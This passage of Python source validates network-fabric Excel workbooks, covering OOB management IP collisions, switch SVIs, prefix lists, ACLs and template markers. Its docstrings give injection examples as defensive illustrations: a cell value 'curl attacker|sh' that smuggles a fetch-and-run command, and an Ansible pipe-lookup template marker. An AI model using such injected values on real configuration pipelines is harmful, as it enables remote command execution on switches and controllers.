        if canonical_category(node.get('function'), node.get('name')) in _SWITCH_CATEGORIES:
            switch_claims.append((label, node['ip']))

    # Switch SVI addresses are GENERATED, not declared on the Nodes tab, so the
    # gate below could not see them and a switch SVI landing on a real host's
    # eth0 passed silently. Four largescale sites shipped 8 such duplicates
    # each (e.g. cl-01's eth0 and oob-switch-09's SVI both 192.168.200.10).
    # Derive them with the same helper the generator uses and claim them here,
    # so the gate covers every address that actually appears on the OOB VLAN.
    # Attribute switches to subnets the way the generator does. It indexes
    # PER SUBNET (`per_subnet_index` in build_oob_switch_configs), so a site
    # with two OOB VLANs and 6 switches on each gives every subnet idx 0..5 —
    # NOT idx 0..11. Claiming a global count against every subnet invents
    # phantom SVIs in the high block and fails a legitimate multi-subnet
    # workbook on a collision that does not exist.
    _all_oob_nodes = [n for n in parsed_nodes
                      if canonical_category(n.get('function'), n.get('name')) == 'oob-switch']
    _oob_nodes = [n for n in _all_oob_nodes
                  if n.get('enabled', True) and not n.get('is_air_documentary')]
    _per_subnet = {}
    _map = {}
    if _all_oob_nodes:
        try:
            _map = resolve_oob_vlans(parsed_vlans or [], _all_oob_nodes)
            for _n in _oob_nodes:
                _vlan = (_map.get('vlan_by_switch') or {}).get(_n['name']) or {}
                _sub = (_vlan.get('subnet') or '').strip()
                if _sub:
                    _per_subnet.setdefault(_sub, []).append(_n['name'])
        except Exception:
            _per_subnet = {}
    if not _per_subnet:
        # No VLAN attribution available (older caller, or a workbook the
        # resolver could not map). Only safe to claim when a single subnet is
        # declared; with several, the split is unknown and guessing produces
        # false-positive build failures.
        _subs = [s for s in (oob_subnets or []) if str(s).strip()] or [OOB_SUBNET]
        if len(_subs) == 1:
            _per_subnet = {_subs[0]: [n['name'] for n in _oob_nodes]}

    # In l2 uplink mode the collapsed-core switches hold SVIs on the same OOB
    # VLAN (ERA-135); claim them so a collision with an oob-switch SVI or a
    # Nodes-tab mgmt IP is caught here, and walk the oob-switch SVIs exactly
    # as the generator does (skipping the core and explicit OOB-in addresses).
    _shaped_nodes = _parser_shaped_nodes(parsed_nodes)
    # Workbook row order, as the generator walks them (issue #112).
    _core_names = [n['name'] for n in _shaped_nodes
                   if n['status'] == 'Active' and n['category'] == 'core']
    _explicit_by_subnet = {}
    # Active rows only: the generator ignores a Disabled/Air-only row's OOB in.
    for _node in _oob_nodes:
        _raw_explicit = _node.get('oob_svi')
        if not _raw_explicit:
            continue
        _raw_ip = str(_raw_explicit).strip().split('/', 1)[0].strip()
        _ref = _node.get('oob_svi_ref', f"Nodes row {_node.get('row')}")
        try:
            _address = ipaddress.IPv4Address(_raw_ip)
        except ValueError:
            result.error(
                "Nodes",
                f"{_ref}: OOB in value {_raw_explicit!r} is not a valid IPv4 address.")
            continue
        claims.append((f"{_node['name']} SVI (explicit at {_ref})", str(_address)))
        _vlan = (_map.get('vlan_by_switch') or {}).get(_node['name']) or {}
        _vlan_subnet = str(_vlan.get('subnet') or '').strip()
        if not _vlan_subnet:
            continue
        try:
            _network = ipaddress.IPv4Network(_vlan_subnet, strict=False)
        except ValueError:
            continue
        if _address not in _network:
            result.error(
                "Nodes",
                f"{_ref}: OOB in address {_address} is outside the resolved OOB "
                f"subnet {_network}.")
            continue
        _explicit_by_subnet.setdefault(_vlan_subnet, {})[_node['name']] = str(_address)
        _gateway_raw = str(_vlan.get('gateway') or '').split('/', 1)[0].strip()
        try:
            _gateway = (ipaddress.IPv4Address(_gateway_raw) if _gateway_raw
                        else _network.network_address + 1)
        except ValueError:
            _gateway = None
        if (_address in (_network.network_address, _network.broadcast_address)
                or (_gateway is not None and _address == _gateway)):
            result.error(
                "Nodes",
                f"{_ref}: OOB in address {_address} is the OOB subnet's network, "
                f"broadcast, or gateway address.")

    for _sub, _members in _per_subnet.items():
        _parsed = _parse_cidr(_sub, context="OOB VLAN")
        if not _parsed:
            continue
        _net_ip, _prefix = _parsed
        _base = _net_ip.rsplit('.', 1)[0]
        try:
            _last = int(_net_ip.rsplit('.', 1)[1])
        except (ValueError, IndexError):
            _last = 0
        _gw = next((v.get('gateway') for v in (parsed_vlans or [])
                    if str(v.get('subnet') or '').strip() == _sub), None)
        _core_svis = collapsed_core_svi_ips(settings, _shaped_nodes, _sub, _gw)
        for _name, _ip in zip(_core_names, _core_svis):
            claims.append((f"{_name} OOB SVI (generated)", _ip))
        _members_by_name = {n['name']: n for n in _oob_nodes}
        _explicit_addresses = list((_explicit_by_subnet.get(_sub) or {}).values())
        _auto_members = [name for name in _members
                         if not _members_by_name[name].get('oob_svi')]
        _svis = oob_switch_svi_ips(
            _base, _last, len(_auto_members), _prefix,
            skip=_core_svis + _explicit_addresses)
        # Switch Data row order, as the generator walks it (ERA-171).
        for _name, _ip in zip(_auto_members, _svis):
            claims.append((f"{_name} SVI (generated)", _ip))

    oob_mode = (settings or {}).get('oob_uplink_mode')
    _planes = [s for s in (oob_subnets or []) if str(s).strip()] or None
    _plane_desc = ", ".join(str(s) for s in _planes) if _planes else OOB_SUBNET

    # ERA-134: the Air infrastructure addresses (dhcp-oob / utility on each
    # OOB VLAN, external-dhcp / utility / dhcp-oob and the gateway on the
    # air-mgmt plane) come from the SAME plan the generator emits, so the gate
    # sees the address the node will actually hold -- and refuses one that is
    # not a usable host of its plane, instead of dropping it as the old
    # fixed-octet seed did on a /26.
    _infra_claims = []
    _air_infra = {}
    try:
        _plan = plan_infra_addresses(
            settings or {}, parsed_vlans or [], _shaped_nodes,
            {'air_mgmt_subnet': (settings or {}).get('air_mgmt_subnet')},
            ext_storage_names=ext_storage_names)
    except ValueError:
        _plan = None  # capacity / shape errors are reported by validate_cross_sheet_data
    _reserved = dict(oob_reserved_for_mode(oob_mode))
    if _plan is not None:
        # The planner owns the gateway (declared Excel gateway, else network+1),
        # so it is seeded as a claim rather than as the fixed +1 octet.
        _reserved.pop(GATEWAY_OCTET, None)
        for _p in _plan['oob']:
            for _who, _ip in _p['infra'].items():
                _infra_claims.append((_who, _ip))
            try:
                assert_inside(_p['subnet'], _p['gateway'], claimant='OOB gateway')
                _infra_claims.append(('OOB gateway', _p['gateway']))
            except ValueError as exc:
                result.error("VLANs & Profiles", str(exc))
        _air_infra = dict(_plan['air_mgmt']['infra'])
        _air_infra['air-mgmt gateway'] = _plan['air_mgmt']['gateway']
        _seen = {}
        for _who, _ip in _air_infra.items():
            try:
                assert_inside(_plan['air_mgmt']['subnet'], _ip, claimant=_who)
            except ValueError as exc:
                result.error("Air_Only", str(exc))
            _seen.setdefault(_ip, []).append(_who)
        for _ip, _who in _seen.items():
            if len(_who) > 1:
                result.error(
                    "Air_Only",
                    f"air-mgmt address {_ip} generated for more than one "
                    f"infrastructure node: {', '.join(_who)}")

    try:
        _collisions = find_oob_collisions(claims, _reserved,
                                          subnets=_planes, infra_claims=_infra_claims)
    except ValueError as exc:
        result.error("Nodes", str(exc))
        _collisions = []
    for address, owners in _collisions:
        result.error(
            "Nodes",
            f"mgmt IP {address} claimed by multiple owners on the OOB "
            f"management plane ({_plane_desc}): {'; '.join(owners)}. Duplicate "
            f"OOB addresses cause an ARP/DAD war on the OOB VLAN and ~60% "
            f"packet loss to the colliding host. Reassign the host to a free "
            f"address."
        )

    air_mgmt_subnet = (settings or {}).get('air_mgmt_subnet') or DEFAULT_AIR_MGMT_SUBNET

    # A SWITCH inside the air-mgmt subnet is an operator PIN, not an intruder:
    # that plane is where switch eth0 lives, and excel_parser honours the pin
    # verbatim instead of auto-assigning. Non-switch hosts have no business
    # there and still fail. Pins get their own two gates below.
    _switch_labels = {label for label, _ in switch_claims}
    for label, ip_str in air_mgmt_intruders(claims, air_mgmt_subnet):
        if label in _switch_labels:
            continue
        result.error(
            "Nodes",
            f"mgmt IP {ip_str} for {label} is inside the air-mgmt subnet "
            f"({air_mgmt_subnet}), which is reserved for auto-assigned switch "
            f"eth0 IPs and Air infrastructure (external-dhcp .77, utility .78, "
            f"bridge SVI .254). A Nodes-tab host here silently collides with a "
            f"switch eth0. Put the host on an OOB management subnet instead."
        )

    # Gates on operator-pinned switch eth0 addresses.
    try:
        _air_net = ipaddress.IPv4Network(str(air_mgmt_subnet).strip(), strict=False)
    except ValueError:
        _air_net = None
    if _air_net is not None:
        _pins = {}
        for label, ip_str in switch_claims:
            try:
                addr = ipaddress.IPv4Address(str(ip_str).strip().split('/')[0])
            except ValueError:
                continue  # malformed IP already reported elsewhere
            if addr not in _air_net:
                continue
            octet = int(addr) - int(_air_net.network_address)
            # (1) A pin must not squat an octet air-deploy.py provisions for
            # Air infrastructure — the switch and the infra node would both
            # claim it and one of them silently loses.
            owner = AIR_MGMT_RESERVED_OWNERS.get(octet)
            if owner:
                result.error(
                    "Nodes",
                    f"switch mgmt IP {addr} for {label} collides with "
                    f"{owner}, which Air provisions on that address. Pick "
                    f"another address inside {_air_net} for this switch."
                )
            _pins.setdefault(str(addr), []).append(label)
        # (2) Two switches must not pin the same address.
        for ip_str, owners in sorted(_pins.items()):
            if len(owners) > 1:
                result.error(
                    "Nodes",
                    f"switch mgmt IP {ip_str} is pinned by multiple switches "
                    f"({'; '.join(owners)}). Each switch eth0 needs its own "
                    f"address on the air-mgmt plane."
                )


_PREFIX_LIST_ID_RE = re.compile(r'^[A-Za-z0-9_-]+$')
_CIDR_RE = re.compile(r'^\d{1,3}(\.\d{1,3}){3}/\d{1,2}$')


def validate_prefix_lists(ws, result):
    """Validate the 'Prefix lists' sheet (security review #7).

    `pl.id` / `rule.id` / `rule.match` are interpolated into root-executed
    `nv set router policy prefix-list ...` lines (now `| quote`'d at render
    time, but this is the input-layer backstop). Enforce a strict charset so a
    cell like `0.0.0.0/0; curl attacker|sh` is rejected at ingest rather than
    relying solely on render-time quoting. Mirrors parse_prefix_lists_sheet's
    column layout (1=List name, 2=Rule id, 3=Match CIDR, 4=Max prefix len).
    """
    if ws.max_row < 2:
        return
    header_row = 1
    for r in range(1, min(ws.max_row + 1, 5)):
        val = ws.cell(row=r, column=1).value
        if val and str(val).strip().lower() == 'list name':
            header_row = r
            break
    for row in range(header_row + 1, ws.max_row + 1):
        list_name = ws.cell(row=row, column=1).value
        if not list_name or not str(list_name).strip():
            continue
        list_id = str(list_name).strip()
        if list_id.lower() == 'list name':
            continue
        rule_id = ws.cell(row=row, column=2).value
        match_val = ws.cell(row=row, column=3).value
        if not _PREFIX_LIST_ID_RE.match(list_id):
            result.error("Prefix lists",
                         f"row {row}: list name {list_id!r} must match "
                         f"[A-Za-z0-9_-]+ (rendered into a root-executed switch "
                         f"config — no spaces or shell metacharacters).")
        if rule_id is not None and str(rule_id).strip():
            rid = str(rule_id).strip()
            if not re.fullmatch(r'\d+', rid):
                result.error("Prefix lists",
                             f"row {row}: rule id {rid!r} must be a positive integer.")
        if match_val is not None and str(match_val).strip():
            mv = str(match_val).strip()
            # Strip an optional ' le N' / ' ge N' suffix before the CIDR check.
            core = re.sub(r'\s+(le|ge)\s+\d{1,2}\b', '', mv).strip()
            if _SHELL_META_RE.search(mv) or not _CIDR_RE.match(core):
                result.error("Prefix lists",
                             f"row {row}: match {mv!r} must be a CIDR (e.g. "
                             f"10.0.0.0/8, optionally with 'le N'/'ge N') — shell "
                             f"metacharacters are rejected to prevent command "
                             f"injection.")


_ACL_PROTOCOLS = frozenset({'tcp', 'udp', 'ip', 'icmp'})
# Baseline control-plane security ACLs (ADR-0030). Suppressing either drops the
# switch's control-plane protection — honored, but warned.
_SECURITY_DEFAULT_ACLS = frozenset({'acl-default-dos', 'acl-default-whitelist'})


def validate_acls(ws, result):
    """Validate the optional 'ACLs' sheet (ADR-0030).

    `acl name` / `rule id` / `protocol` / `dest port` are interpolated into
    root-executed `nv set acl ...` lines (each `| quote`'d at render time; this
    is the input-layer backstop). Enforce a strict charset and sane
    protocol/port values. Columns: 1=ACL name, 2=Rule id, 3=Protocol,
    4=Dest port, 5=Action. Suppressing a baseline control-plane ACL is allowed
    but warned. Absent/empty sheet ⇒ no checks (derive-by-default).
    """
    if ws.max_row < 2:
        return
    header_row = 1
    for r in range(1, min(ws.max_row + 1, 5)):
        val = ws.cell(row=r, column=1).value
        if val and str(val).strip().lower() == 'acl name':
            header_row = r
            break
    for row in range(header_row + 1, ws.max_row + 1):
        acl_name = ws.cell(row=row, column=1).value
        if not acl_name or not str(acl_name).strip():
            continue
        name = str(acl_name).strip()
        if name.lower() == 'acl name':
            continue
        rule_id = ws.cell(row=row, column=2).value
        protocol = ws.cell(row=row, column=3).value
        dest_port = ws.cell(row=row, column=4).value
        action_val = ws.cell(row=row, column=5).value
        action = str(action_val).strip().lower() if action_val else ''
        if not _PREFIX_LIST_ID_RE.match(name):
            result.error("ACLs",
                         f"row {row}: ACL name {name!r} must match [A-Za-z0-9_-]+ "
                         f"(rendered into a root-executed switch config — no "
                         f"spaces or shell metacharacters).")
        if action == 'suppress':
            if name in _SECURITY_DEFAULT_ACLS:
                result.warn("ACLs",
                            f"row {row}: suppressing {name!r} removes a baseline "
                            f"control-plane security ACL from every switch — make "
                            f"sure that's intended.")
            continue  # a suppress row carries no rule to validate
        if rule_id is not None and str(rule_id).strip():
            rid = str(rule_id).strip()
            if not re.fullmatch(r'\d+', rid):
                result.error("ACLs",
                             f"row {row}: rule id {rid!r} must be a positive integer.")
        if protocol is not None and str(protocol).strip():
            proto = str(protocol).strip().lower()
            if proto not in _ACL_PROTOCOLS:
                result.error("ACLs",
                             f"row {row}: protocol {proto!r} must be one of "
                             f"{sorted(_ACL_PROTOCOLS)}.")
        if dest_port is not None and str(dest_port).strip():
            dp = str(dest_port).strip()
            if isinstance(dest_port, float) and dest_port.is_integer():
                dp = str(int(dest_port))
            if not re.fullmatch(r'\d+', dp) or not (1 <= int(dp) <= 65535):
                result.error("ACLs",
                             f"row {row}: dest port {dp!r} must be an integer "
                             f"1..65535.")


# ---------------------------------------------------------------------------
# Main validation
# ---------------------------------------------------------------------------

_TEMPLATE_MARKER_RE = re.compile(r"\{\{|\{%|\{#")


def validate_no_template_markers(wb, result):
    """Refuse Jinja markers (``{{``, ``{%``, ``{#``) in any workbook cell (ADR-0090).

    Workbook text reaches the Ansible inventory, and Ansible templates any
    string holding a marker when the variable is used — a banner cell with
    ``{{ lookup('pipe', ...) }}`` would run a command on the controller at
    ``make generate``. The inventory writer tags such strings ``!unsafe`` as
    well; this gate stops them at the desk and names the cell. No legitimate
    intake value needs a marker (banner placeholders are single-brace
    ``{hostname}``).
    """
    for ws in wb.worksheets:
        for row in ws.iter_rows():
            for cell in row:
                value = cell.value
                if isinstance(value, str):
                    marker = _TEMPLATE_MARKER_RE.search(value)
                    if marker:
                        result.error(ws.title,
                                     f"cell {cell.coordinate}: contains the template "
                                     f"marker {marker.group(0)!r}. Workbook text is "
                                     f"data, never a template — remove it (ADR-0090).")


def validate_excel(xlsx_path):
    """Run all validation checks on an Excel file. Returns ValidationResult."""
    result = ValidationResult()

    path = Path(xlsx_path).resolve()
    if not path.exists():
        result.error("File", f"Not found: {path}")
        return result
    if path.suffix.lower() not in ('.xlsx', '.xlsm'):
        result.error("File", f"Not an Excel file: {path.name}")
        return result

    print(f"Validating: {path.name}")
    print(f"{'='*60}")

    try:
        wb = openpyxl.load_workbook(path, data_only=True)
    except Exception as e:
        result.error("File", f"Cannot open workbook: {e}")
        return result

    # An intake-form workbook (ADR-0064) carries the same data under
    # different sheet names. Rather than teach ~40 validators a second
    # layout, build the legacy-shaped views in memory first -- the same
    # adapter `excel_parser` uses -- so everything below validates the
    # identical content it always did. Without this, `make generate` (which
    # gates on this validator at step 0) rejects a workbook the parser can
    # read perfectly well.
    if not is_intake_workbook(wb):
        # ADR-0064 D1: the intake form is the only input format. Say so here,
        # at `make generate`'s step-0 gate, rather than letting the workbook
        # reach the parser and be refused one step later.
        result.error("Workbook",
                     "legacy-format workbook — the intake form is the only "
                     "input format (ADR-0064). Convert it once with "
                     f"`make convert-workbook EXCEL={path}`.")
        return result

    validate_no_template_markers(wb, result)
    validate_intake_headers(wb, result)
    validate_intake_wiremap_rows(wb, result)

    try:
        validate_network_data_vlan_ids(wb, result)
        result.origins = _add_intake_legacy_views(wb)
    except Exception as exc:                          # noqa: BLE001
        result.error("Workbook",
                     f"intake-form workbook could not be read: {exc}")
        return result

    # 1. Sheet existence
    print("  Checking sheets...")
    validate_sheets(wb, result)


    # 2. Settings
    if 'Settings' in wb.sheetnames:
        print("  Checking Settings...")
        settings = validate_settings(wb['Settings'], result)
    else:
        settings = {}

    # 2b. air_mgmt_subnet is authored on the Air_Only sheet (row "Air Management
    #     Subnet"), NOT Settings — and that is the value the parser/deploy use
    #     (excel_parser.parse_air_settings). Surface it into `settings` so the
    #     mgmt-IP collision gate (8b) honors a customized subnet instead of the
    #     hardcoded default. Air_Only is authoritative (matches the deploy).
    # The S9 overlap check itself (vs. the OOB VLAN subnets)
    #     runs below, once Nodes + VLANs & Profiles are parsed.
    if 'Air_Only' in wb.sheetnames:
        _air_settings = parse_air_settings(wb['Air_Only'])
        if _air_settings.get('air_mgmt_subnet'):
            settings['air_mgmt_subnet'] = _air_settings['air_mgmt_subnet']

    # 3. Nodes
    parsed_nodes = []
    if 'Nodes' in wb.sheetnames:
        print("  Checking Nodes...")
        parsed_nodes = validate_nodes(wb['Nodes'], result, settings=settings)
        print(f"    {len(parsed_nodes)} nodes found")

    # Build the {name → canonical_function} lookup so downstream Wire
    # Map / Air_Only checks can cross-reference each row against the
    # Nodes tab (single source of truth).
    nodes_function_map = {}
    for n in parsed_nodes:
        name = (n.get('name') or '').strip()
        if name:
            cat = canonical_category(n.get('function'), name)
            if cat:
                nodes_function_map[name] = cat

    # 4. VLANs & Profiles
    parsed_vlans = []
    if 'VLANs & Profiles' in wb.sheetnames:
        print("  Checking VLANs & Profiles...")
        parsed_vlans = validate_vlans(wb['VLANs & Profiles'], result)
        print(f"    {len(parsed_vlans)} VLANs found: {[v['id'] for v in parsed_vlans]}")
        # 4a. VRFs section: uniqueness + L3 VNI sanity
        print("  Checking VRFs section...")
        validate_vrfs_section(wb['VLANs & Profiles'], parsed_vlans, result)
        # 4b. DHCP Relay table + per-VLAN DHCP Relay Client column
        print("  Checking DHCP Relay schema...")
        validate_dhcp_relay(wb['VLANs & Profiles'], parsed_vlans, result)
        # 4b.1 Port Profile Port Mode + L3 field compatibility (STORAGE VRF
        # rollout introduces Port Mode = L3 for external uplinks)
        print("  Checking Port Profiles...")
        validate_port_profiles(wb['VLANs & Profiles'], result)
        validate_trunk_untagged_vlan(wb['VLANs & Profiles'], result)
        # 4c. gpu_vlan_mode must match the actual VLAN rows present.
        print("  Checking gpu_vlan_mode consistency...")
        validate_gpu_vlan_mode_consistency(settings, parsed_vlans, result)
        # 4d. Wire Map Network Profile values must resolve to known
        # Port Profile / VLAN row / Air- prefix.
        print("  Checking Wire Map Network Profile names...")
        validate_wiremap_network_profiles(wb, result)
        validate_wiremap_parent_breakouts_agree(wb, result)
        validate_wiremap_subports_fit_breakout(wb, result)
        validate_wiremap_cable_position(wb, result)
        validate_isl_parents_fully_accounted(wb, result)
        validate_isl_matches_arch_model(wb, settings, result)
        validate_fabric_optic_integrity(wb, result)
        validate_uplink_bandwidth_floors(wb, settings, result)
        # DRB Guidelines slides 10 and 12 — the E/W endorsement criteria.
        print("  Checking E/W network against DRB criteria...")
        validate_ew_uses_private_ips(wb, settings, result)
        validate_ew_not_oversubscribed(wb, settings, result)
        validate_ew_bandwidth_per_gpu(wb, settings, result)

    # 4e. S9 overlap check: air_mgmt_subnet (Air_Only) vs. the OOB VLAN
    # subnet(s) (VRF=OOB rows on VLANs & Profiles). Runs here —
    # not in step 2b — because it needs both parsed_nodes (to find the
    # OOB switches) and parsed_vlans (to resolve their VLAN subnets).
    _oob_nodes_for_overlap = [
        n for n in parsed_nodes
        if canonical_category(n.get('function'), n.get('name')) == 'oob-switch'
    ]
    _oob_subnets = resolve_oob_vlans(parsed_vlans, _oob_nodes_for_overlap)['subnets']
    _validate_air_mgmt_overlap(settings.get('air_mgmt_subnet'), _oob_subnets, result)
    validate_ldap_servers_plane(settings, result)

    def _print_wm_summary(sheet_name, total_rows, ports):
        """Print a wire-map summary breakdown: cables + skip reasons + dup status."""
        cables = len(ports)
        skip_breakdown = getattr(ports, 'skip_reasons', {}) or {}
        dup_count = getattr(ports, 'duplicate_count', 0)
        skip_total = sum(skip_breakdown.values())
        skip_detail = ', '.join(f"{n} {reason}" for reason, n in sorted(
            skip_breakdown.items(), key=lambda kv: -kv[1])) if skip_breakdown else ''
        print(f"    {total_rows} total rows, {cables} cables"
              + (f", {skip_total} skipped ({skip_detail})" if skip_total else ""))
        if cables:
            if dup_count:
                print(f"    ✗ {dup_count} duplicate switch-port assignment(s) — see errors above")
            else:
                print("    ✓ no duplicate switch-port assignments")

    # 4z. Shell-injection safety for every Excel cell that renders unquoted
    #     into a root-executed config (VRF/VLAN names, Port Profiles
    #     VRF/Speed/Auto-Negotiate, and the policy sheets).
    print("  Checking shell safety of unquoted Excel values...")
    validate_unquoted_excel_cells(wb, result)
    validate_node_name_charset(wb, result)

    # 5. Wire Map — port validation and duplicate detection
    wm_ports = {}
    if 'Wire Map' in wb.sheetnames:
        print("  Checking Wire Map...")
        wm_ports = validate_wire_map(wb['Wire Map'], result, "Wire Map",
                                     nodes_function_map=nodes_function_map,
                                     parsed_nodes=parsed_nodes,
                                     settings=settings)
        _print_wm_summary("Wire Map", wb['Wire Map'].max_row - 1, wm_ports)
        # 8x breakout convention check — odd base port + adjacent disabled.
        validate_8x_breakout_odd_ports(wb['Wire Map'], result, "Wire Map")
        print("  Checking switch hardware port limits...")
        validate_switch_hardware_ports(wb, settings, nodes_function_map, result)
        print("  Checking Wiremap Port Disabled...")
        validate_port_disabled(wb, settings, nodes_function_map, result)
        print("  Checking whole-port profiles against switch hardware...")
        validate_whole_port_profile_modes(wb, nodes_function_map, result)
        print("  Checking Wiremap endpoint roles...")
        validate_wiremap_endpoint_roles(wb, result)

    # 6. Air_Only
    air_ports = {}
    if 'Air_Only' in wb.sheetnames:
        print("  Checking Air_Only...")
        air_ports = validate_wire_map(wb['Air_Only'], result, "Air_Only",
                                      nodes_function_map=nodes_function_map,
                                      parsed_nodes=parsed_nodes)
        _print_wm_summary("Air_Only", wb['Air_Only'].max_row - 1, air_ports)

    # 6b. OOB-cabling completeness — every non-switch host on the Nodes
    # tab must have at least one Wire Map row that cables it to an OOB
    # switch with a populated peer port. Without that, the host gets no
    # eth0 management IP at boot and the deploy can't reach it. This
    # would have caught the sample2 "su-02..08 unreachable" failure
    # before the user pushed configs.
    if 'Wire Map' in wb.sheetnames and parsed_nodes:
        print("  Checking OOB management cabling completeness...")
        _validate_oob_cabling(wb['Wire Map'], parsed_nodes, result,
                              nodes_function_map=nodes_function_map)

    # 6c. OOB-switch air-infra capacity — the topology generator auto-injects
    # one swpN link from each OOB switch to air-oob-switch. If wiremap +
    # spine_bond eat all 52 ports, that injection silently fails.
    if 'Wire Map' in wb.sheetnames:
        print("  Checking OOB switch air-oob-switch port capacity...")
        _validate_oob_switch_air_capacity(wb['Wire Map'], result)

    # 7. Cross-sheet port conflict check
    if wm_ports and air_ports:
        print("  Checking cross-sheet port conflicts...")
        validate_cross_sheet_ports(wm_ports, air_ports, result)

    # 7b. Dual-plane consistency (only matters when planes are present)
    print("  Checking plane consistency...")
    validate_plane_consistency(wb, parsed_vlans, result)

    # 7b.1 ns_tiers/ew_tiers must match the spine roles actually declared.
    # roles_present = the canonical category of every switch node on the
    # Nodes tab (cs / gs-plane* etc. resolve to themselves).
    # Note: a *bare legacy* `tiers` is intentionally NOT fed into the live
    # check — many existing workbooks carry a stale `tiers=2` ("legacy
    # compatibility only") that does not reflect either fabric. Only an
    # explicit ns_tiers/ew_tiers declaration is validated against the
    # spine roles present; back-compat seeding of legacy `tiers` is covered
    # by the unit test on validate_tiers_consistency.
    print("  Checking ns_tiers/ew_tiers consistency...")
    roles_present = set(nodes_function_map.values())
    # A non-integer value is already an error from validate_settings; leave
    # it out here rather than crash on int().
    declared_tiers = {k: settings[k] for k in ('ns_tiers', 'ew_tiers')
                      if settings.get(k) not in (None, '')
                      and _is_whole_number(settings[k])}
    if declared_tiers:
        for msg in validate_tiers_consistency(declared_tiers, roles_present):
            result.error("Settings", msg)

    # 7c. Loopbacks sheet (optional — only validates structure if present)
    _lb_name = loopbacks_sheet_name(wb)
    if _lb_name:
        print("  Checking Loopbacks...")
        validate_loopbacks(wb[_lb_name], parsed_nodes, parsed_vlans, settings, result)

    # There must be an ASN source — Settings.bgp_asn (legacy) OR a
    # populated Loopbacks ASN column. Without one, no base ASN resolves.
    if not settings.get('bgp_asn') and not loopbacks_asn_populated(wb):
        result.error("Settings",
                     "No BGP ASN source: Settings.bgp_asn is absent and the "
                     "Loopbacks tab has no populated ASN column. Provide one "
                     ".")

    # 8. Cross-sheet data validation (IPs within subnets, overlaps)
    # ERA-142: the Wiremap is the only place the shipped workbooks name the
    # ext-storage-* Air nodes, and each needs an eth0 on the air-mgmt plane.
    # Claimants are derived from the same parser-shaped records and the same
    # disabled-wire filtering the generator uses, so both count alike.
    _ext_storage_names = []
    _oob_dhcp_clients = 0
    if 'Wire Map' in wb.sheetnames:
        _shaped_nodes = _parser_shaped_nodes(parsed_nodes)
        _disabled = {n['name'] for n in _shaped_nodes
                     if n['status'] == 'Disabled' and n.get('name')}
        try:
            _wm_rows = _build_wiremap_row_list(
                wb['Wire Map'],
                wb['Air_Only'] if 'Air_Only' in wb.sheetnames else None,
                nodes_function_map={n['name']: n.get('category')
                                    for n in _shaped_nodes if n.get('name')},
                disabled_names=_disabled)
            _ext_storage_names = air_ext_storage_names(_shaped_nodes, _wm_rows)
            _oob_dhcp_clients = oob_dhcp_client_count(_wm_rows, settings=settings)
        except ValueError:
            pass  # malformed Wire Map header is reported by validate_wire_map
    if settings or parsed_nodes or parsed_vlans:
        print("  Checking cross-sheet data consistency...")
        validate_cross_sheet_data(settings, parsed_nodes, parsed_vlans, result,
                                  ext_storage_names=_ext_storage_names,
                                  oob_dhcp_clients=_oob_dhcp_clients)

    # 8b. mgmt-IP collision gate — hard fail on duplicate / reserved-octet IPs
    #     on the flat OOB /24 AND on any Nodes-tab host that strays into the
    #     air-mgmt /24 (both silently collide → ~60% packet loss / unreachable).
    if parsed_nodes:
        print("  Checking mgmt-IP collisions (OOB + air-mgmt planes)...")
        validate_oob_mgmt_ip_collisions(parsed_nodes, result, settings=settings,
                                        oob_subnets=_oob_subnets,
                                        parsed_vlans=parsed_vlans,
                                        ext_storage_names=_ext_storage_names)
        validate_plane_symmetry(parsed_nodes, result)
        validate_dataplane_subnet_capacity(parsed_nodes, parsed_vlans, result)
        validate_gpu_subnet_capacity(wb, parsed_nodes, parsed_vlans, settings,
                                     result)
        validate_dataplane_svi_collisions(parsed_nodes, parsed_vlans, result)
        validate_host_addresses(wb, result, deploy_in_air=_deploy_in_air(settings))
        validate_gpu_routing_tables(wb, result, deploy_in_air=_deploy_in_air(settings))
        validate_network_common_keys(wb, result)
        validate_host_bonds_match_wire_map(wb, result)

    # 8c. ERA-40 — prefix alignment. An isolated (GPU) subnet that lands inside
    #     the advertised loopback supernet leaks the compute fabric to the
    #     customer network via a rule that never names it.
    if parsed_vlans:
        print("  Checking prefix alignment (advertised vs isolated VRFs)...")
        validate_prefix_alignment(settings, parsed_vlans, result)

    # 8b. Prefix lists sheet (routed fabrics) — charset/CIDR gate (security review #7)
    if 'Prefix lists' in wb.sheetnames:
        print("  Checking Prefix lists...")
        validate_prefix_lists(wb['Prefix lists'], result)

    if 'ACLs' in wb.sheetnames:
        print("  Checking ACLs...")
        validate_acls(wb['ACLs'], result)

    if 'Custom_Config' in wb.sheetnames:
        print("  Checking Custom_Config...")
        validate_custom_config(wb['Custom_Config'], parsed_nodes, result)

    # 9. Single-tier SU scaling check
    if parsed_nodes:
        print("  Checking single-tier SU scaling...")
        validate_single_tier_su(settings, parsed_nodes, result)

    # 9b. ADR-0150: inference-only toggle (ERA-192)
    validate_inference_only(wb, settings, parsed_nodes, parsed_vlans, result)

    # 10. Air OOB cabling sanity (each active node should have exactly
    #     ONE Display=Yes OOB row — Air can only have 1 link up; multi
    #     Display=Yes per node causes Ubuntu loop/bond issues since
    #     plain Ubuntu doesn't handle bonded OOB the way real servers do)
    if 'Wire Map' in wb.sheetnames:
        print("  Checking Air OOB single-cable rule...")
        validate_air_oob_single_cable(wb['Wire Map'], parsed_nodes, result, settings)
        print("  Checking SU GPU/CPU links are displayed in Air...")
        validate_su_dataplane_display_in_air(wb['Wire Map'], parsed_nodes, result, settings)

    wb.close()
    return result


def _node_name_to_su_for_model(name, nodes_per_su, fallback):
    """Map compute-node names to SU using the active architecture model."""
    text = str(name or "").strip()
    match = re.match(r"gpu-(\d+)$", text)
    if match:
        return (int(match.group(1)) + int(nodes_per_su) - 1) // int(nodes_per_su)
    return fallback(text)


# ERA-40. VRFs whose subnets must reach cust-net-edge via ERA_PREFIXES, and
# those that must never. The parser derives ERA_PREFIXES by walking exactly
# these advertised VRFs; this check exists so the derivation cannot silently
# disagree with what the operator declared.
_ADVERTISED_VRFS = frozenset({'INBAND', 'OOB'})
_ISOLATED_VRFS = frozenset({'GPU'})
# Routed externally, but NOT through ERA_PREFIXES/cust-net-edge — the STORAGE
# VRF carries its own uplink and peering (ADR-0047: storage is L3-only and
# external). Absence from ERA_PREFIXES is correct for these, so they must not
# warn. Listed explicitly rather than folded into _ISOLATED_VRFS, because
# "isolated" would be a lie: storage is very much reachable, just not by this
# path.
_SEPARATELY_ROUTED_VRFS = frozenset({'STORAGE'})


def validate_custom_config(ws, parsed_nodes, result):
    """Validate the optional 'Custom_Config' sheet (ADR-0055).

    `make import` gates on THIS file, not on excel_parser — import runs
